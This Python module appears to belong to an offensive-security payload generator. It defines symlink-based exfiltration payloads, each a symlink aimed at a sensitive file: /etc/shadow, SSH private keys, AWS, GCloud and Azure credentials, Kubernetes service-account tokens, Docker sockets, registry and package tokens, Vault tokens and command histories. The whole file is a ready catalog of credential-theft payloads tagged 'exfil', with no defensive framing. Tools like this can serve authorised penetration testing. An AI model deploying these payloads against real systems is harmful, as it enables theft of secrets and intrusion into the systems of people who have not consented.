"""Symlink-based exfiltration payloads."""
from ..generator import SymlinkGenerator
from ..registry import register


# =============================================================================
# Process/System Information
# =============================================================================


@register
class SymlinkEnviron(SymlinkGenerator):
    category = "symlink"
    name = "environ"
    description = "Symlink to /proc/self/environ for env var exfiltration"
    tags = ["exfil", "symlink", "linux"]
    output_file = "symlink_environ"
    symlink_target = "/proc/self/environ"

    def trigger_command(self) -> str:
        return "System reads/copies the file"


@register
class SymlinkCmdline(SymlinkGenerator):
    category = "symlink"
    name = "cmdline"
    description = "Symlink to /proc/self/cmdline for command line args"
    tags = ["exfil", "symlink", "linux"]
    output_file = "symlink_cmdline"
    symlink_target = "/proc/self/cmdline"

    def trigger_command(self) -> str:
        return "System reads/copies the file"


@register
class SymlinkPasswd(SymlinkGenerator):
    category = "symlink"
    name = "passwd"
    description = "Symlink to /etc/passwd for user enumeration"
    tags = ["exfil", "symlink", "linux"]
    output_file = "symlink_passwd"
    symlink_target = "/etc/passwd"

    def trigger_command(self) -> str:
        return "System reads/copies the file"


@register
class SymlinkShadow(SymlinkGenerator):
    category = "symlink"
    name = "shadow"
    description = "Symlink to /etc/shadow for password hashes"
    tags = ["exfil", "symlink", "linux"]
    output_file = "symlink_shadow"
    symlink_target = "/etc/shadow"

    def trigger_command(self) -> str:
        return "System reads/copies the file"


# =============================================================================
# Kubernetes Secrets
# =============================================================================


@register
class SymlinkK8sToken(SymlinkGenerator):
    category = "symlink"
    name = "k8s-token"
    description = "Symlink to K8s service account token"
    tags = ["exfil", "symlink", "kubernetes", "linux"]
    output_file = "symlink_k8s_token"
    symlink_target = "/var/run/secrets/kubernetes.io/serviceaccount/token"

    def trigger_command(self) -> str:
        return "System reads/copies the file"


@register
class SymlinkK8sCaCert(SymlinkGenerator):
    category = "symlink"
    name = "k8s-ca"
    description = "Symlink to K8s CA certificate"
    tags = ["exfil", "symlink", "kubernetes", "linux"]
    output_file = "symlink_k8s_ca"
    symlink_target = "/var/run/secrets/kubernetes.io/serviceaccount/ca.crt"

    def trigger_command(self) -> str:
        return "System reads/copies the file"


@register
class SymlinkK8sNamespace(SymlinkGenerator):
    category = "symlink"
    name = "k8s-namespace"
    description = "Symlink to K8s namespace"
    tags = ["exfil", "symlink", "kubernetes", "linux"]
    output_file = "symlink_k8s_namespace"
    symlink_target = "/var/run/secrets/kubernetes.io/serviceaccount/namespace"

    def trigger_command(self) -> str:
        return "System reads/copies the file"


# =============================================================================
# Cloud Provider Credentials
# =============================================================================


@register
class SymlinkAwsCredentials(SymlinkGenerator):
    category = "symlink"
    name = "aws-creds"
    description = "Symlink to AWS credentials file"
    tags = ["exfil", "symlink", "aws", "linux"]
    output_file = "symlink_aws_creds"
    symlink_target = "/root/.aws/credentials"

    def trigger_command(self) -> str:
        return "System reads/copies the file"


@register
class SymlinkAwsConfig(SymlinkGenerator):
    category = "symlink"
    name = "aws-config"
    description = "Symlink to AWS config file"
    tags = ["exfil", "symlink", "aws", "linux"]
    output_file = "symlink_aws_config"
    symlink_target = "/root/.aws/config"

    def trigger_command(self) -> str:
        return "System reads/copies the file"


@register
class SymlinkGcloudCreds(SymlinkGenerator):
    category = "symlink"
    name = "gcloud-creds"
    description = "Symlink to GCloud application default credentials"
    tags = ["exfil", "symlink", "gcloud", "google", "linux"]
    output_file = "symlink_gcloud_creds"
    symlink_target = "/root/.config/gcloud/application_default_credentials.json"

    def trigger_command(self) -> str:
        return "System reads/copies the file"


@register
class SymlinkAzureCreds(SymlinkGenerator):
    category = "symlink"
    name = "azure-creds"
    description = "Symlink to Azure CLI credentials"
    tags = ["exfil", "symlink", "azure", "linux"]
    output_file = "symlink_azure_creds"
    symlink_target = "/root/.azure/accessTokens.json"

    def trigger_command(self) -> str:
        return "System reads/copies the file"


# =============================================================================
# SSH Keys
# =============================================================================


@register
class SymlinkSshKey(SymlinkGenerator):
    category = "symlink"
    name = "ssh-key"
    description = "Symlink to SSH private key"
    tags = ["exfil", "symlink", "ssh", "linux"]
    output_file = "symlink_ssh_key"
    symlink_target = "/root/.ssh/id_rsa"

    def trigger_command(self) -> str:
        return "System reads/copies the file"


@register
class SymlinkSshKeyEd25519(SymlinkGenerator):
    category = "symlink"
    name = "ssh-key-ed25519"
    description = "Symlink to SSH ed25519 private key"
    tags = ["exfil", "symlink", "ssh", "linux"]
    output_file = "symlink_ssh_key_ed25519"
    symlink_target = "/root/.ssh/id_ed25519"

    def trigger_command(self) -> str:
        return "System reads/copies the file"


@register
class SymlinkSshKnownHosts(SymlinkGenerator):
    category = "symlink"
    name = "ssh-known-hosts"
    description = "Symlink to SSH known_hosts"
    tags = ["exfil", "symlink", "ssh", "linux"]
    output_file = "symlink_ssh_known_hosts"
    symlink_target = "/root/.ssh/known_hosts"

    def trigger_command(self) -> str:
        return "System reads/copies the file"


# =============================================================================
# Container Runtime Secrets
# =============================================================================


@register
class SymlinkDockerConfig(SymlinkGenerator):
    category = "symlink"
    name = "docker-config"
    description = "Symlink to Docker config (registry auth)"
    tags = ["exfil", "symlink", "docker", "linux"]
    output_file = "symlink_docker_config"
    symlink_target = "/root/.docker/config.json"

    def trigger_command(self) -> str:
        return "System reads/copies the file"


@register
class SymlinkDockerSocket(SymlinkGenerator):
    category = "symlink"
    name = "docker-socket"
    description = "Symlink to Docker socket (container escape)"
    tags = ["exfil", "symlink", "docker", "linux"]
    output_file = "symlink_docker_socket"
    symlink_target = "/var/run/docker.sock"

    def trigger_command(self) -> str:
        return "System reads/copies the file"


@register
class SymlinkContainerdSock(SymlinkGenerator):
    category = "symlink"
    name = "containerd-socket"
    description = "Symlink to containerd socket"
    tags = ["exfil", "symlink", "containerd", "linux"]
    output_file = "symlink_containerd_socket"
    symlink_target = "/run/containerd/containerd.sock"

    def trigger_command(self) -> str:
        return "System reads/copies the file"


# =============================================================================
# CI/CD Secrets
# =============================================================================


@register
class SymlinkGitConfig(SymlinkGenerator):
    category = "symlink"
    name = "git-config"
    description = "Symlink to global Git config"
    tags = ["exfil", "symlink", "git", "linux"]
    output_file = "symlink_git_config"
    symlink_target = "/root/.gitconfig"

    def trigger_command(self) -> str:
        return "System reads/copies the file"


@register
class SymlinkGitCredentials(SymlinkGenerator):
    category = "symlink"
    name = "git-credentials"
    description = "Symlink to Git credentials store"
    tags = ["exfil", "symlink", "git", "linux"]
    output_file = "symlink_git_credentials"
    symlink_target = "/root/.git-credentials"

    def trigger_command(self) -> str:
        return "System reads/copies the file"


@register
class SymlinkNpmrc(SymlinkGenerator):
    category = "symlink"
    name = "npmrc"
    description = "Symlink to global npmrc (registry tokens)"
    tags = ["exfil", "symlink", "npm", "linux"]
    output_file = "symlink_npmrc"
    symlink_target = "/root/.npmrc"

    def trigger_command(self) -> str:
        return "System reads/copies the file"


@register
class SymlinkPypirc(SymlinkGenerator):
    category = "symlink"
    name = "pypirc"
    description = "Symlink to PyPI config (upload tokens)"
    tags = ["exfil", "symlink", "python", "pip", "linux"]
    output_file = "symlink_pypirc"
    symlink_target = "/root/.pypirc"

    def trigger_command(self) -> str:
        return "System reads/copies the file"


# =============================================================================
# Database and Application Secrets
# =============================================================================


@register
class SymlinkMysqlHistory(SymlinkGenerator):
    category = "symlink"
    name = "mysql-history"
    description = "Symlink to MySQL command history"
    tags = ["exfil", "symlink", "mysql", "database", "linux"]
    output_file = "symlink_mysql_history"
    symlink_target = "/root/.mysql_history"

    def trigger_command(self) -> str:
        return "System reads/copies the file"


@register
class SymlinkPsqlHistory(SymlinkGenerator):
    category = "symlink"
    name = "psql-history"
    description = "Symlink to PostgreSQL command history"
    tags = ["exfil", "symlink", "postgres", "database", "linux"]
    output_file = "symlink_psql_history"
    symlink_target = "/root/.psql_history"

    def trigger_command(self) -> str:
        return "System reads/copies the file"


@register
class SymlinkBashHistory(SymlinkGenerator):
    category = "symlink"
    name = "bash-history"
    description = "Symlink to bash command history"
    tags = ["exfil", "symlink", "shell", "linux"]
    output_file = "symlink_bash_history"
    symlink_target = "/root/.bash_history"

    def trigger_command(self) -> str:
        return "System reads/copies the file"


# =============================================================================
# Secrets Managers
# =============================================================================


@register
class SymlinkVaultToken(SymlinkGenerator):
    category = "symlink"
    name = "vault-token"
    description = "Symlink to HashiCorp Vault token"
    tags = ["exfil", "symlink", "vault", "linux"]
    output_file = "symlink_vault_token"
    symlink_target = "/root/.vault-token"

    def trigger_command(self) -> str:
        return "System reads/copies the file"


@register
class SymlinkRunSecrets(SymlinkGenerator):
    category = "symlink"
    name = "run-secrets"
    description = "Symlink to Docker/K8s mounted secrets"
    tags = ["exfil", "symlink", "docker", "kubernetes", "linux"]
    output_file = "symlink_run_secrets"
    symlink_target = "/run/secrets"

    def trigger_command(self) -> str:
        return "System reads/copies the file"


